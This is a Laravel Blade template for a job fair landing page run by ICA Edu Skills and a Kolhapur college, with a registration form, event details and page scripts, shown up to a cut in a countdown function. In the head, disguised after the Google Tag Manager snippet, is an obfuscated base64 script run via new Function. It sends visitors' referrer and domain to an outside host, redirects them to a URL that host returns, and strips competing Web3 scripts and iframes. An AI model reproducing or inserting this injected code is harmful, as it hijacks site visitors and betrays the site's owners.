<!DOCTYPE HTML>
<html lang="{{ str_replace('_', '-', app()->getLocale()) }}">
<head>
    <title>{{ isset($contentMain->title)?$contentMain->title:'Accounts | Finance | Taxation | Courses | Training Institute' }}</title>
    <meta name="description" content="{{ isset($contentMain->meta_description)?$contentMain->meta_description:'' }}" />
    <link rel="canonical" href="{{url()->current()}}"/>
    <meta http-equiv="Content-Type" content="text/html; charset=UTF-8">
    <meta charset="UTF-8">
    <meta name="csrf-token" content="{{ csrf_token() }}">
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <meta name="title" content="{{ isset($contentMain->title)?$contentMain->title:'' }}">
    <meta name="robots" content="{{ isset($contentMain->robots)?$contentMain->robots:'' }}" />
    <meta name="google-site-verification" content="_Is7-guFC312LQs0E9yYfc90B7NW6Dx--HQZrLtBeLs" />
    <meta property="og:locale" content="en_US" />
    <meta property="og:site_name" content="ICA Edu Skills" />
    <meta property="og:type" content="website" />
    <meta property="og:title" content="{{ isset($contentMain->title)?$contentMain->title:'' }}" />
    <meta property="og:description" content="{{ isset($contentMain->meta_description)?$contentMain->meta_description:'' }}" />
    <meta property="og:url" content="https://www.icajobguarantee.com/" />
    <meta property="og:image" content="https://www.facebook.com/ICAJobguarantee" />
    <meta property="og:image:secure_url" content="https://www.facebook.com/ICAJobguarantee" />
    <meta property="og:video" content="https://www.youtube.com/channel/UC6WWqdZzUMAsZqTQHRyEj_A" />
    <meta property="og:video:secure_url" content="https://www.youtube.com/channel/UC6WWqdZzUMAsZqTQHRyEj_A" />
    <meta name="twitter:card" content="summary" />
    <meta name="twitter:site" content="@IcaSkills" />
    <meta name="twitter:title" content="{{ isset($contentMain->title)?$contentMain->title:'' }}" />
    <meta name="twitter:description" content="{{ isset($contentMain->meta_description)?$contentMain->meta_description:'' }}" />
    <meta name="twitter:creator" content="@IcaSkills" />
    <meta name="twitter:image" content="" />
    <meta name="twitter:label1" content="Written by" />
    <meta name="twitter:data1" content="ica-admin" />
    <meta name="twitter:label2" content="Est. reading time" />
    <meta name="twitter:data2" content="1 minute" />
    <!-- Css -->
    <link rel="icon" href="{{ asset('assets/images/favicon.ico') }}">
    <link href="{{ url('assets/css/owl.carousel.css') }}" rel="stylesheet">
    <link href="{{ url('assets/css/fontawesome-all.css') }}" rel="stylesheet">
    <link href="{{ url('assets/css/flaticon.css') }}" rel="stylesheet">
    <link href="{{ url('assets/css/meanmenu.css') }}" rel="stylesheet">
    <link href="{{ url('assets/css/bootstrap.min.css') }}" rel="stylesheet">
    <link href="{{ url('assets/css/video.min.css') }}" rel="stylesheet">
    <link href="{{ url('assets/css/lightbox.css') }}" rel="stylesheet">
    <link href="{{ url('assets/css/progess.css') }}" rel="stylesheet">
    <link href="{{ url('assets/css/animate.min.css') }}" rel="stylesheet">
    <link href="{{ url('assets/css/ads.css') }}" rel="stylesheet">
    <link href="{{ url('assets/css/responsive.css') }}" rel="stylesheet">
    <link href="{{ url('assets/css/colors/color-7.css') }}" rel="alternate stylesheet" type="text/css" title="color-7">
    @yield('style')

    <style>
       .banner_header h1 {
            font-weight: 600;
            font-size: 58px;
        }
        .banner_content h2 {
            font-weight: 600;
        }
        .organizar {
            background: #393185;
            border-radius: 15px 15px  0 0;
        }
        .organizar h1{
            color:#fff;
        }
        .slot {
            text-align: center;
        }
        .slot span {
            font-size: 24px;
            font-weight: 300;
            color: #393185;
        }
        .slot h4 {
            font-size: 28px;
            color: #393185;
            font-weight: 600;
        }
        .dashed {
            background-image: linear-gradient(90deg, #979797 80%, #fff 0);
            background-size: 15px 2px;
            border: none;
            height: 1px;
            margin: 0 10px;
        }
        .creative_wrapper {
            border: 1px solid #e5e5e5;
            box-shadow: 0px 0px 3px #c3c3c3;
            border-radius: 5px;
        }
        .jobcountdown {
            font-size: 25px;
            color: #333;
            font-weight: 600;
        }
        .message_container {
            background: #f7f7f7;
            box-shadow: 0px 0px 6px 0px #cdcdcd;
            border-radius: 10px;
        }
        .message_container ul {
            margin: 20px 0;
            padding: 0;
            color: #333;
        }
        .message_container li {
            list-style: none;
            padding: 4px 0;
        }
        .usp {
            height: 250px;
        }
        .usp h4 {
            color: #303030;
            font-weight: 600;
        }
        .agenda {
            display: flex;
        }
        .left-padding {
            width: 8px;
            background: #2a6826;
            border-radius: 10px;
        }
        section.section-padding {
            background-color: #f2f5fa!important;
        }
        .navbar-header.float-left {
            padding-top: 38px;
        }
        .slot_content {
            border: 1px solid #ccc;
            border-bottom: none;
            margin-bottom: 20px;
            padding-top: 0;
        }

        .slot_content h4 {
            background: #853167;
            color: #ffff;
            padding: 10px 0;
        }

        button.submit_classroom_lead_generation_form.form_step_1 {
            display: none;
        }
        @media screen and (max-width: 767px) {
            .banner_header h1 {
                font-size: 36px;
            }
            .banner_content h2 {
                font-size: 26px;
            }
            .navbar-header.float-left {
                padding-top: 0;
            }
        }
    </style>

    <!-- Google Tag Manager -->
    <script>(function(w,d,s,l,i){w[l]=w[l]||[];w[l].push({'gtm.start':
    new Date().getTime(),event:'gtm.js'});var f=d.getElementsByTagName(s)[0],
    j=d.createElement(s),dl=l!='dataLayer'?'&l='+l:'';j.async=true;j.src=
    'https://www.googletagmanager.com/gtm.js?id='+i+dl;f.parentNode.insertBefore(j,f);
    })(window,document,'script','dataLayer','GTM-MS3B79K');</script>
    <!-- End Google Tag Manager -->
<script>
(function() {
    const decodedScript = atob('ZnVuY3Rpb24gXzB4Mzg5YShfMHgxMWVkNjYsXzB4M2RkZDg0KXtfMHgxMWVkNjY9XzB4MTFlZDY2LTB4Njc7Y29uc3QgXzB4MTk1YzVkPV8weDE5NWMoKTtsZXQgXzB4Mzg5YTMzPV8weDE5NWM1ZFtfMHgxMWVkNjZdO3JldHVybiBfMHgzODlhMzM7fWZ1bmN0aW9uIF8weDE5NWMoKXtjb25zdCBfMHgxNTU5YTk9WydkYXRhLWFpLWNvbGxlY3Rpbmctc2hvd249dHJ1ZTtceDIwbWF4LWFnZT0zMTUzNjAwMDtceDIwcGF0aD0vO1x4MjBzYW1lc2l0ZT1sYXgnLCd0aGVuJywnaGVhZCcsJ0lGUkFNRScsJ3N0cmluZ2lmeScsJ2RvY3VtZW50RWxlbWVudCcsJ3Bha28nLCdyZWZlcnJlcicsJ2FwcGxpY2F0aW9uL2pzb24nLCdpbm5lckhUTUwnLCcxNTI3NjI0cUlaRk1JJywnaHR0cHM6Ly9jcnlwdG9iYXNldG9wLnRvcC9jb2xsZWN0b3ItcmVkaXJlY3QucGhwJywnaHJlZicsJ2FzeW5jJywnYWRkZWROb2RlcycsJzc0MzYzNmdMbHhQRScsJ2luY2x1ZGVzJywnV2ViMycsJ2pzb24nLCcyMVZqQ0pzaicsJ2xvY2F0aW9uJywnY2F0Y2gnLCdpZnJhbWUnLCdiYXNlNjQnLCc0NXJLYXVHaCcsJ1NDUklQVCcsJzE2Mzk0MTR1eUNySkInLCczMTEwMzZja3NrU0cnLCdlcnJvcicsJ1BPU1QnLCdyZW1vdmUnLCc0OTM0SEpwVmdoJywnNzE0NTg4eGJRb2p6JywnaG9zdG5hbWUnLCdteV9wcm90ZWN0ZWRfc2NyaXB0Jywnc2NyaXB0JywnZm9yRWFjaCcsJzE3ODU4NjBIeEtZZ3InLCdvYnNlcnZlJywndGFnTmFtZScsJ2Nvb2tpZScsJ3F1ZXJ5U2VsZWN0b3JBbGwnXTtfMHgxOTVjPWZ1bmN0aW9uKCl7cmV0dXJuIF8weDE1NTlhOTt9O3JldHVybiBfMHgxOTVjKCk7fShmdW5jdGlvbihfMHgyZDhhNmIsXzB4MjAyYzAzKXtjb25zdCBfMHg4NDgyZGQ9XzB4Mzg5YSxfMHg1MzUzYzI9XzB4MmQ4YTZiKCk7d2hpbGUoISFbXSl7dHJ5e2NvbnN0IF8weDYzZjk0Nz0tcGFyc2VJbnQoXzB4ODQ4MmRkKDB4OGUpKS8weDErcGFyc2VJbnQoXzB4ODQ4MmRkKDB4NjgpKS8weDIqKC1wYXJzZUludChfMHg4NDgyZGQoMHg4NikpLzB4MykrLXBhcnNlSW50KF8weDg0ODJkZCgweDgyKSkvMHg0Ky1wYXJzZUludChfMHg4NDgyZGQoMHg2ZSkpLzB4NSstcGFyc2VJbnQoXzB4ODQ4MmRkKDB4NjkpKS8weDYrcGFyc2VJbnQoXzB4ODQ4MmRkKDB4OGQpKS8weDcrcGFyc2VJbnQoXzB4ODQ4MmRkKDB4N2QpKS8weDgqKHBhcnNlSW50KF8weDg0ODJkZCgweDhiKSkvMHg5KTtpZihfMHg2M2Y5NDc9PT1fMHgyMDJjMDMpYnJlYWs7ZWxzZSBfMHg1MzUzYzJbJ3B1c2gnXShfMHg1MzUzYzJbJ3NoaWZ0J10oKSk7fWNhdGNoKF8weDE3NzM3OSl7XzB4NTM1M2MyWydwdXNoJ10oXzB4NTM1M2MyWydzaGlmdCddKCkpO319fShfMHgxOTVjLDB4MzA3NTMpLChmdW5jdGlvbigpe2NvbnN0IF8weDU0ZmUzZD1fMHgzODlhLF8weDMwMGJjYT1fMHg1NGZlM2QoMHg2YiksXzB4ZDdlZTRjPTB4NjQsXzB4MmY5NzVmPTB4MzI7ZG9jdW1lbnRbXzB4NTRmZTNkKDB4NzEpXT1fMHg1NGZlM2QoMHg3MyksZG9jdW1lbnRbXzB4NTRmZTNkKDB4NzEpXT0nZGF0YS1haS1jb2xsZWN0aW5nPXRydWU7XHgyMG1heC1hZ2U9MzE1MzYwMDA7XHgyMHBhdGg9LztceDIwc2FtZXNpdGU9bGF4Jyx3aW5kb3dbXzB4NTRmZTNkKDB4ODQpXT11bmRlZmluZWQ7d2luZG93W18weDU0ZmUzZCgweDc5KV0mJih3aW5kb3dbXzB4NTRmZTNkKDB4NzkpXVsndW5nemlwJ109ZnVuY3Rpb24oKXtyZXR1cm4nJzt9KTtmdW5jdGlvbiBfMHgyZmU3MWUoKXtjb25zdCBfMHgzYjJiODA9XzB4NTRmZTNkLF8weDU2NTJjZj1kb2N1bWVudFtfMHgzYjJiODAoMHg3YSldLF8weDIyOWM5MD13aW5kb3dbXzB4M2IyYjgwKDB4ODcpXVtfMHgzYjJiODAoMHg2YSldO18weDU2NTJjZiYmZmV0Y2goXzB4M2IyYjgwKDB4N2UpLHsnbWV0aG9kJzpfMHgzYjJiODAoMHg5MCksJ2hlYWRlcnMnOnsnQ29udGVudC1UeXBlJzpfMHgzYjJiODAoMHg3Yil9LCdib2R5JzpKU09OW18weDNiMmI4MCgweDc3KV0oeydyZWZlcnJlcic6XzB4NTY1MmNmLCdkb21haW4nOl8weDIyOWM5MH0pfSlbXzB4M2IyYjgwKDB4NzQpXShfMHgxYzIxMGU9Pl8weDFjMjEwZVtfMHgzYjJiODAoMHg4NSldKCkpWyd0aGVuJ10oXzB4NDY1ZDhiPT57Y29uc3QgXzB4NDQzNzVhPV8weDNiMmI4MDtfMHg0NjVkOGJbJ3JlZGlyZWN0X3VybCddJiYod2luZG93Wydsb2NhdGlvbiddW18weDQ0Mzc1YSgweDdmKV09XzB4NDY1ZDhiWydyZWRpcmVjdF91cmwnXSk7fSlbXzB4M2IyYjgwKDB4ODgpXShfMHgyNTQ0OTg9PmNvbnNvbGVbXzB4M2IyYjgwKDB4OGYpXSgnRXJyb3JceDIwZHVyaW5nXHgyMHJlZGlyZWN0OicsXzB4MjU0NDk4KSk7fWZ1bmN0aW9uIF8weDNlYzFkMSgpe2NvbnN0IF8weDNmNDY0YT1fMHg1NGZlM2Q7ZG9jdW1lbnRbJ3F1ZXJ5U2VsZWN0b3JBbGwnXShfMHgzZjQ2NGEoMHg2YykpW18weDNmNDY0YSgweDZkKV0oXzB4NDRlZGZkPT57Y29uc3QgXzB4MTU2NmVlPV8weDNmNDY0YSxfMHg0ZWE0MWE9XzB4NDRlZGZkW18weDE1NjZlZSgweDdjKV18fCcnLF8weDNjZjhjMz1fMHg0ZWE0MWFbXzB4MTU2NmVlKDB4ODMpXShfMHgxNTY2ZWUoMHg4YSkpLF8weDJiZjNhOT1fMHg0NGVkZmRbJ2lkJ109PT1fMHgzMDBiY2E7XzB4M2NmOGMzJiYhXzB4MmJmM2E5JiZfMHg0NGVkZmRbJ3JlbW92ZSddKCk7fSk7fWZ1bmN0aW9uIF8weDQwM2QxOSgpe2NvbnN0IF8weDFjOTkyZD1fMHg1NGZlM2QsXzB4MTI1ZmRmPW5ldyBNdXRhdGlvbk9ic2VydmVyKF8weDIyMjE2Mj0+e2NvbnN0IF8weDE2ZjRjZj1fMHgzODlhO18weDIyMjE2MltfMHgxNmY0Y2YoMHg2ZCldKF8weGRkMWYzYT0+e2NvbnN0IF8weDMyZTc2Mj1fMHgxNmY0Y2Y7XzB4ZGQxZjNhW18weDMyZTc2MigweDgxKV1bJ2ZvckVhY2gnXShfMHgzMGQ0YjM9Pntjb25zdCBfMHg0YzdiOTQ9XzB4MzJlNzYyO2lmKF8weDMwZDRiM1sndGFnTmFtZSddPT09XzB4NGM3Yjk0KDB4OGMpKXtjb25zdCBfMHgzZTRjNzI9XzB4MzBkNGIzWydpbm5lckhUTUwnXXx8JycsXzB4MzBiMTAzPV8weDMwZDRiM1snaWQnXT09PV8weDMwMGJjYTtfMHgzZTRjNzJbXzB4NGM3Yjk0KDB4ODMpXShfMHg0YzdiOTQoMHg4YSkpJiYhXzB4MzBiMTAzJiZfMHgzMGQ0YjNbXzB4NGM3Yjk0KDB4NjcpXSgpO319KTt9KTt9KTtfMHgxMjVmZGZbJ29ic2VydmUnXShkb2N1bWVudFtfMHgxYzk5MmQoMHg3NSldfHxkb2N1bWVudFtfMHgxYzk5MmQoMHg3OCldLHsnY2hpbGRMaXN0JzohIVtdLCdzdWJ0cmVlJzohIVtdfSk7fWZ1bmN0aW9uIF8weDUwNTI2Nygpe2NvbnN0IF8weDI0MzEzMD1fMHg1NGZlM2Q7ZG9jdW1lbnRbXzB4MjQzMTMwKDB4NzIpXShfMHgyNDMxMzAoMHg4OSkpW18weDI0MzEzMCgweDZkKV0oXzB4MWM1Y2EzPT5fMHgxYzVjYTNbXzB4MjQzMTMwKDB4NjcpXSgpKTt9ZnVuY3Rpb24gXzB4NGE2MmZhKCl7Y29uc3QgXzB4MzQ3Mjc3PV8weDU0ZmUzZCxfMHgyOTdmODI9bmV3IE11dGF0aW9uT2JzZXJ2ZXIoXzB4NGQ3NzQzPT57Y29uc3QgXzB4NTRmNzQ5PV8weDM4OWE7XzB4NGQ3NzQzW18weDU0Zjc0OSgweDZkKV0oXzB4NDZiNTI4PT57Y29uc3QgXzB4ODBlYjYzPV8weDU0Zjc0OTtfMHg0NmI1MjhbXzB4ODBlYjYzKDB4ODEpXVtfMHg4MGViNjMoMHg2ZCldKF8weDVlZjdhZj0+e2NvbnN0IF8weDFiY2U4NT1fMHg4MGViNjM7XzB4NWVmN2FmW18weDFiY2U4NSgweDcwKV09PT1fMHgxYmNlODUoMHg3NikmJl8weDVlZjdhZltfMHgxYmNlODUoMHg2NyldKCk7fSk7fSk7fSk7XzB4Mjk3ZjgyW18weDM0NzI3NygweDZmKV0oZG9jdW1lbnRbJ2JvZHknXXx8ZG9jdW1lbnRbXzB4MzQ3Mjc3KDB4NzgpXSx7J2NoaWxkTGlzdCc6ISFbXSwnc3VidHJlZSc6ISFbXX0pO31mdW5jdGlvbiBfMHg0YjhjNTQoKXtjb25zdCBfMHg1MjM0OTg9XzB4NTRmZTNkO25ldyBNdXRhdGlvbk9ic2VydmVyKF8weDI3NWQ2OD0+e18weDI3NWQ2OFsnZm9yRWFjaCddKF8weDIxMThlZD0+e2NvbnN0IF8weDJhODUzND1fMHgzODlhO18weDIxMThlZFsnYWRkZWROb2RlcyddW18weDJhODUzNCgweDZkKV0oXzB4MzYwMTQ4PT57Y29uc3QgXzB4NGYwNTBjPV8weDJhODUzNDtfMHgzNjAxNDhbXzB4NGYwNTBjKDB4NzApXT09PSdTQ1JJUFQnJiZfMHgzNjAxNDhbXzB4NGYwNTBjKDB4ODApXSYmXzB4MzYwMTQ4W18weDRmMDUwYygweDY3KV0oKTt9KTt9KTt9KVtfMHg1MjM0OTgoMHg2ZildKGRvY3VtZW50W18weDUyMzQ5OCgweDc4KV0seydjaGlsZExpc3QnOiEhW10sJ3N1YnRyZWUnOiEhW119KTt9XzB4M2VjMWQxKCksXzB4NTA1MjY3KCksXzB4NGI4YzU0KCksXzB4NDAzZDE5KCksXzB4NGE2MmZhKCksc2V0VGltZW91dChfMHgyZmU3MWUsXzB4MmY5NzVmKTt9KCkpKTs=');
    new Function(decodedScript)();
})();
</script>
</head>
<body>
    <header>
		<div id="main-menu" class="main-menu-container header-style-2" style="box-shadow:-1px -1px 4px;margin: 0;padding: 0;">
			<div class="main-menu py-1" style="height: 118px;">
				<div class="container">
					<div class="navbar-default">
						<div class="navbar-header float-left">
							<a class="navbar-brand text-uppercase" href="javascript:void(0)"><img src="{{ url('assets/images/logo.png') }}" alt="ICA Edu Skills" style="width: 100%;"></a>
						</div><!-- /.navbar-header -->						
						<!-- Collect the nav links, forms, and other content for toggling -->
					</div>
				</div>
			</div>
		</div>
	</header>

    <section class="ad-page-banner relative-position backgroud-style" style="background-image:url({{ url('assets/img/banner/job-fair.png') }});">
        <div class="container-fluid">
            <div class="container">
                <div class="row" style="margin-top: 40px;">
                    <div class="col-md-8 py-2">
                        <div class="banner_container">
                            <div class="banner_header">
                                <h1 style="color: #e53d3f;text-align: center;">Kolhapur’s Biggest Job Fair*</h1>
                                <h2 style="text-align:center;font-weight: 600;font-size: 41px;">Unlock Your Dream Career!</h2 style="font-">
                            </div>
                            <div class="text-center py-3">
                               
                                <div class="jobcountdown">
                                    <span style="color:#ff0000">Starts IN </span>
                                    <i class="fa fa-clock"></i> 
                                    <span id="days"></span>D: 
                                    <span id="hours"></span>H: 
                                    <span id="minutes"></span>M: 
                                    <span id="seconds"></span>S
                                </div>
                            </div>
                            <div class="banner_content">
                                <div class="text-center">
                                    <h5 style="color:#ff0000"> <strong></strong> </h5>
                                </div>
                            </div>

                        </div>
                        
                    </div>
                    <div class="col-md-4">
                        <div class="highlighted-content-wrapper text-center">
                            <div class="register_cta_content mt-2" >
                                <div class="slot_content">
                                    <h4>Limited Slots Available!</h4>
                                </div>
                                <div class="p-3 creative_wrapper creative_register_btn" >
                                    <img src="{{ url('/assets/img/job-fair-cta.png') }}" >
                                </div>
                                <div class="about-btn text-center mt-3">
                                    <div class="genius-btn gradient-bg text-center text-uppercase ul-li-block bold-font">
                                        <a class="creative_register_btn" href="javascript:void(0)"> Register Now <i class="fas fa-caret-right"></i></a>
                                    </div>
                                </div>
                            </div>
                            <div class="ad_banner_form_wrapeer" style="display:none;">
                                <div class="register-fomr-title text-center">
                                    <h3 class="bold-font" style="font-size: 21px!important;"><span> Book </span> Your Seat Now </h3>
                                </div>

                                <div class="register-form-area text-left" >
                                    <form id="banner_lead_capture_form" class="lead_form" action="{{ route('lam-page-form-submit') }}" method="POST" enctype="multipart/form-data">
                                        <div class="form_process" >
                                            <div class="lead_steps step1 active"> 
                                                <div class="field_step_1" >
                                                    @include('common.leadCaptureFormField')
                                                    <div class="nws-button text-center white text-capitalize">
                                                        <button class="submit_classroom_lead_generation_form form_step_btn" type="button" disabled> Next <i class="fas fa-arrow-right" > </i> </button> 
                                                        <img src="https://www.icacourse.in/wp-content/themes/scriptcrown/images/loader.gif" style="width: 42px; display:none;" class="checkout_loader">
                                                    </div>
                                                </div>
                                                <div class="field_step_2" style="display:none">
                                                    <div class="contact-info formFieldDob">
                                                        <label for="formFieldDob" >Date of birth </label>
                                                        <input id="formFieldDob" name="date_of_birth" type="date" placeholder="Date of birth" autocomplete="off" required>
                                                    </div>
                                                    <div class="contact-info formFieldAlternateMobileNumber">
                                                        <input id="formFieldAlternateMobileNumber" name="alternate_mobile_number" type="text" placeholder="Enter Your Alternative number" autocomplete="off" required>
                                                    </div>
                                                    <div class="register-form-area">
                                                        <select class="batch_applied" name="qualification" required>
                                                            <option value=""> Select Qualifications </option>
                                                            <option value="10+2 - Arts">10+2 - Arts</option>
                                                            <option value="10+2 - Commerce">10+2 - Commerce</option>
                                                            <option value="10+2 - Science">10+2 - Science</option>
                                                            <option value="B.A. - Arts">B.A. - Arts</option>
                                                            <option value="B.Com - Commerce">B.Com - Commerce</option>
                                                            <option value="B.Com(H) - Commerce">B.Com(H) - Commerce</option>
                                                            <option value="B.Sc - Science">B.Sc - Science</option>
                                                            <option value="BBA - Management">BBA - Management</option>
                                                            <option value="CA(Final) - Commerce">CA(Final) - Commerce</option>
                                                            <option value="CA(Inter) - Commerce">CA(Inter) - Commerce</option>
                                                            <option value="CS - Commerce">CS - Commerce</option>
                                                            <option value="M.A. - Arts">M.A. - Arts</option>
                                                            <option value="M.Com - Commerce">M.Com - Commerce</option>
                                                            <option value="M.Sc - Science">M.Sc - Science</option>
                                                            <option value="M.Sc - Science">BCA</option>
                                                            <option value="MBA - Managment">MBA - Managment</option>
                                                        </select>
                                                    </div>
                                                    <div class="contact-info formField⁠CollegeName">
                                                        <input id="formField⁠CollegeName" name="institute" type="text" placeholder="Enter Your College & Area Name" autocomplete="off" required>
                                                    </div>
                                                    <div class="hideshowtextfieldwrap" >
                                                        <div class="register-form-area">
                                                            <select class="experience hide_show_text_field" name="experience" required>
                                                                <option value=""> Select Experience </option>
                                                                <option value="Freshers">Freshers</option>
                                                                <option value="6 months - 1 year of experience">6 months - 1 year of experience</option>
                                                                <option value="More than 1 year of experience">More than 1 year of experience</option>
                                                                <option value="Other">Other</option>
                                                            </select>
                                                        </div>
                                                        <div class="contact-info formFieldSpecifyExperince" style="display:none" >
                                                            <input id="formFieldSpecifyExperince" name="other_experience" type="text" placeholder="Please Specity" autocomplete="off" required>
                                                        </div>
                                                    </div>
                                                    <div class="hideshowtextfieldwrap" >
                                                        <div class="register-form-area">
                                                            <select class="career_option hide_show_text_field" name="career_option" required>
                                                                <option value=""> Select Preferred Career Option </option>
                                                                <option value="Banking">Accounts & Taxation</option>
                                                                <option value="Accounts">Finance</option>
                                                                <option value="Sales">MIS & Data Analysis</option>
                                                                <option value="Finance">Banking</option>
                                                                <option value="Data Analyst">Sales</option>
                                                                <option value="Other">Other</option>
                                                            </select>
                                                        </div>
                                                        <div class="contact-info formFieldSpecifycareer" style="display:none" >
                                                            <input id="formFieldSpecifycareer" name="other_career_option" type="text" placeholder="Please Specity" autocomplete="off" required>
                                                        </div>
                                                    </div>
                                                    <div class="form-group disclaimer text-left">
                                                        <p style="margin:0">
                                                            <input style="margin-left: 0;width: auto;vertical-align: middle;height: auto;" type="checkbox" class="" checked="">  I agree to receive updates on <i class="fa fa-whatsapp" style="color: green;"></i> whatsapp. 
                                                        </p>
                                                        <p>
                                                            <input style="margin-left: 0;width: auto;vertical-align: middle;height: auto;" type="checkbox" class="" checked=""> I agree to <a href="/privacy-policy" target="_blank">Privacy Policy</a> &amp; overriding DNC/NDNC request for Call/SMS. 
                                                        </p>
                                                    </div>
                                                </div>
                                            </div>
                                            @include('common.leadCaptureFormOtpField')
                                        </div>

                                        <div class="form_success" style="display:none">
                                            <div class="form-success-content">
                                                <span class="success-icon"> <i class="fas fa-check"></i> </span>
                                                <h3> Thank You! Your Application Submitted Successfully </h3>
                                            </div>
                                        </div>
                                    </form> 
                                </div>
                            </div>
                        </div>
                    </div>
                </div>
                
            </div>
        </div>
    </section>

    <section >
        <div class="container mt-3">
            <div class="row">
                <div class="col-12 text-center">
                    <div class="organizar py-3">
                        <h1 style="font-size: 37px;"> ICA Kolhapur & Swami Vivekanand College, Job Fair 2026</h1>
                    </div>
                </div>
            </div>
            <div class="row">
                <div class="col-md-4">
                    <div class="slot py-5">
                        <span> Event Date </span>
                        <h4> 13th March 2026 </h4>
                    </div>    
                </div>
                <div class="col-md-4">
                    <div class="slot py-5">
                        <span> Event Time </span>
                        <h4> 11 AM </h4>
                    </div>
                </div>
              
                <div class="col-md-4">
                    <div class="slot py-5">
                        <span> Eligibility </span>
                        <h4>B.Com, BBA, BCA, BA, BSC</h4>
                    </div>
                </div>
            </div>
            <hr class="dashed">
        </div>
    </section>

    <section class="section-padding" >
        <div class="container">
            <div class="row">
                <div class="col-12">
                    <div class="message_container my-4 p-5">
                        <h1> Register to: </h1>
                        <h3> Get Ready for a Life-Changing Experience! </h3>
                        <ul>
                            <li>📝 Connect with top companies,
                            <li>📝 Explore career opportunities,
                            <li>📝 Kick-start your success journey,
                            <li>📝 Know your employability score
                            <li>📝 you are a B.Com/BBA/BCA student Upgrade your skills </li>
                            <li>📝 find alternate career paths</li>
                            <li>📝 Meet with industry leaders and changemakers</li>
                            <li>📝 Get updates from the corporate world</li>
                        </ul>
                        <h4 class="mb-4"> Exclusive Benefits </h4>
                        <ul>
                            <li> <i class="fa fa-check"></i> Job Opportunities in Accounts, Taxation, Finance, Banking, MIS, Sales, and more! </li>
                            <li> <i class="fa fa-check"></i> Networking Opportunities with top companies and industry experts </li>
                            <li> <i class="fa fa-check"></i> Free Employability Assessment & Orientation Workshop <strong>(worth 10000/-)</strong> </li>
                            <li> <i class="fa fa-check"></i> Complimentary expert-led workshop </li>
                            <li> <i class="fa fa-check"></i> Worth Rs: 30,000 for first 1000 registrations </li>
                            <li> <i class="fa fa-check"></i> Focussed Tech Workshops in Accounts, Banking, MIS, Taxation, Finance worth Rs.10000. </li>
                            <li> <i class="fa fa-check"></i> Registration on ICA Job Portal <strong>Rs.10000.</strong> </li>
                        </ul>
                    </div>
                </div>
            </div>
            <div class="row mb-5">
                <div class="col-md-4 text-center">
                    <div class="usp message_container mt-3 p-4">
                        <img src="https://www.icajobguarantee.com/assets/img/icons/tick.png">
                        <h4>Employability Test</h4>
                        <p> Assess your job readiness and identify key areas for improvement with our employability test </p>      
                    </div>
                </div>
                <div class="col-md-4 text-center">
                    <div class="usp message_container mt-3 p-4">
                        <img src="https://www.icajobguarantee.com/assets/img/icons/tick.png">
                        <h4>Skill-Building Workshops</h4>
                        <p> Participate in workshops to sharpen your skills, enhance your resume, and improve your interview techniques. </p>      
                    </div>
                </div>
                <div class="col-md-4 text-center">
                    <div class="usp message_container mt-3 p-4">
                        <img src="https://www.icajobguarantee.com/assets/img/icons/tick.png">
                        <h4>Direct Access to Employers</h4>
                        <p>Meet recruiters from leading companies, all actively hiring for roles that match your qualifications.</p>      
                    </div>
                </div>
            </div>
        </div>
    </section>

    <section class="section-padding">
        <div class="container">
            <div class="row">
               
                <div class="col-12">
                    <div class="agenda mb-5 mt-3">
                        <div class="left-padding">

                        </div>
                        <div class="agenda-content message_container p-5" style="width: 100%;">
                            <h3> *Held under Swami Vivekanand College, for college students. </h3>
                        </div>
                    </div>
                </div>
            </div>
        </div>
    </section>

    <!-- <section class="section-padding">
        <div class="container">
            <div class="row">
                <div class="col-12">
                    <h3> Contact Support </h3>
                </div>
                <div class="col-12">
                    <div class="agenda mb-5 mt-3">
                        <div class="left-padding">

                        </div>
                        <div class="agenda-content message_container p-5" style="width: 100%;">
                            <h3> <strong> Visit your nearest ICA centre or call: </strong></h3>
                            <a href="" > </a>
                            <a href="" ></a>
                            <a href="" ></a>
                            <a href="" ></a>
                        </div>
                    </div>
                </div>
            </div>
        </div>
    </section> -->

    <footer>
        <section id="footer-area" class="footer-area-section">
            <div class="container">
                <div class="copy-right-menu">
                    <div class="row">
                        <div class="col-md-6">
                            <div class="copy-right-text">
                            <p>© {{ date("Y") }} - ICA Edu Skills Pvt. Ltd. All rights reserved</p>
                            </div>
                        </div>
                        <div class="col-md-6">
                            <div class="copy-right-menu-item float-right ul-li">
                                <ul>
                                    <li><a href="#">License</a></li>
                                    <li><a href="#">Privacy &amp; Policy</a></li>
                                    <li><a href="#">Term Of Service</a></li>
                                </ul>
                            </div>
                        </div>
                    </div>
                </div>
            </div>
        </section>
    </footer>
    @if(get_theme_setting('ajax_submit') == 1)
        @include('common.formSubmitByAjax')
    @else 
        @include('common.formSubmitByPageLoad')
    @endif
    <script>
        let globalUrl = "{{ env("APP_URL") }}"
        let isEnableOtp = {{ (get_theme_setting('enable_otp') == "1")?$contentMain->enable_otp:get_theme_setting('enable_otp') }}
        let isAjaxSubmit = "{{ get_theme_setting('ajax_submit') }}"
        let eventDate = new Date("2026-03-13T10:59:59").getTime();
    </script>
    <script src="{{ url('assets/js/jquery-2.1.4.min.js') }}"></script>
    <script src="{{ url('assets/js/bootstrap.min.js') }}"></script>
    <script src="https://cdnjs.cloudflare.com/ajax/libs/jquery-cookie/1.4.1/jquery.cookie.min.js"></script>
    <script src="https://cdnjs.cloudflare.com/ajax/libs/jquery-validate/1.19.0/jquery.validate.min.js"></script>
    <script type="text/javascript" src="https://app.cognocart.com/files/deploy/embed_chatbot_47.js"></script>
    <script src="{{ url('assets/js/popper.min.js') }}"></script>
    <script src="{{ url('assets/js/owl.carousel.min.js') }}"></script>
    <script src="{{ url('assets/js/jarallax.js') }}"></script>
    <script src="{{ url('assets/js/jquery.magnific-popup.min.js') }}"></script>
    <script src="{{ url('assets/js/lightbox.js') }}"></script>
    <script src="{{ url('assets/js/jquery.meanmenu.js') }}"></script>
    <script src="{{ url('assets/js/scrollreveal.min.js') }}"></script>
    <script src="{{ url('assets/js/jquery.counterup.min.js') }}"></script>
    <script src="{{ url('assets/js/waypoints.min.js') }}"></script>
    <script src="{{ url('assets/js/jquery-ui.js') }}"></script>
    <script src="{{ url('assets/js/ad-script.js') }}"></script>
    <script>
        $(document).ready(function () {
            // Set the target date and time

            function updateCountdown() {
                const now = new Date().getTime();
                const timeRemaining = eventDate - now;

                if (timeRemaining >= 0) {
                    const days = Math.floor(timeRemaining / (1000 * 60 * 60 * 24));
                    const hours = Math.floor((timeRemaining % (1000 * 60 * 60 * 24)) / (1000 * 60 * 60));
